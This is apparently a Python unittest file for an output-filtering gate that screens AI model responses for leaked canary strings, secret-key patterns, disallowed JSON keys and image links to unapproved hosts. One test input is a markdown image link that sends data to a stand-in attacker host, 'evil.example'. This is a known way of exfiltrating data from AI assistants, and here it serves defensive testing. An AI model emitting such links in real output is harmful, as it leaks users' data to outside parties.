import unittest
from output_gate import check

class OutTests(unittest.TestCase):
    def test_clean(self): self.assertEqual(check("Hello, here is the answer."), (True, []))
    def test_canary(self): self.assertIn("canary leaked", check("my rules say CANARY-7F3A", canaries=["canary-7f3a"])[1])
    def test_image_exfil(self):
        ok, why = check("![x](https://evil.example/c?d=abc)", allowed_hosts=["docs.example.org"])
        self.assertFalse(ok); self.assertIn("evil.example", why[0])
    def test_allowed_host(self): self.assertTrue(check("[doc](https://docs.example.org/a)", allowed_hosts=["docs.example.org"])[0])
    def test_secret(self): self.assertFalse(check("key " + "AKIA" + "ABCDEFGHIJKLMNOP")[0])  # scan:ignore
    def test_json_shape(self):
        self.assertTrue(check('{"answer": "x"}', json_keys=["answer"])[0])
        self.assertFalse(check('{"answer": "x", "cmd": "y"}', json_keys=["answer"])[0])
        self.assertFalse(check("sure! {json}", json_keys=["answer"])[0])
    def test_classifier_route(self):
        self.assertFalse(check("anything", classifier=lambda t: 0.95)[0])
        self.assertTrue(check("anything", classifier=lambda t: 0.1)[0])

if __name__ == "__main__": unittest.main()
